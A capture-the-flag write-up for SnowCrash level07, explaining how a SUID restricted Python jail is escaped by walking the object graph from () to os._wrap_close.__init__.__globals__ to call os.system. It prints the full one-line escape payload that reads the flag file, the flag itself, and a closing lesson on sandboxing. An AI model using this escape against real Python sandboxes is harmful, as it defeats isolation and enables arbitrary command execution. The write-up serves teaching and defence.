# level07 — Python jail escape via object introspection

## Flag
fiumuikeil8rung8ahcuiperb

## Context
- /opt/snowcrash/level07/snowcrash is SUID flag07 and is level07's login shell.
  It drops into a restricted Python interpreter (jail.py + prisonlib.pyc) that
  runs as flag07. Exiting the jail disconnects back to the previous level.
- The jail blocks `import` and `open`, but does NOT block object introspection
  (__class__, __subclasses__, __globals__).

## Walkthrough
# inside the jail:
#   import os   -> blocked
#   open(...)   -> blocked
# but introspection is open:
().__class__.__base__.__subclasses__()        # lists every loaded class

# escape: reach os.system through a class defined inside the os module
[c for c in ().__class__.__base__.__subclasses__() if c.__name__=='_wrap_close'][0].__init__.__globals__['system']('cat /home/flag07/.flag')
# -> runs as flag07, prints: fiumuikeil8rung8ahcuiperb

ssh level08@localhost -p 4242

## Why it works
- () -> __class__ -> __base__ gives `object`, the root of all classes.
- object.__subclasses__() lists all loaded classes, including os._wrap_close
  (defined inside the os module).
- _wrap_close.__init__.__globals__ IS the os module namespace, so ['system']
  is os.system — reached without ever writing `import`.
- snowcrash is SUID flag07, so the Python process runs as flag07 and the
  command reads flag07's flag.

## Security lesson
Blocking dangerous names (import, open) is not enough to sandbox Python: the
object graph (__class__ / __subclasses__ / __globals__) always leaks back to
os. A real sandbox must also restrict introspection, or run in a separate,
locked-down process.
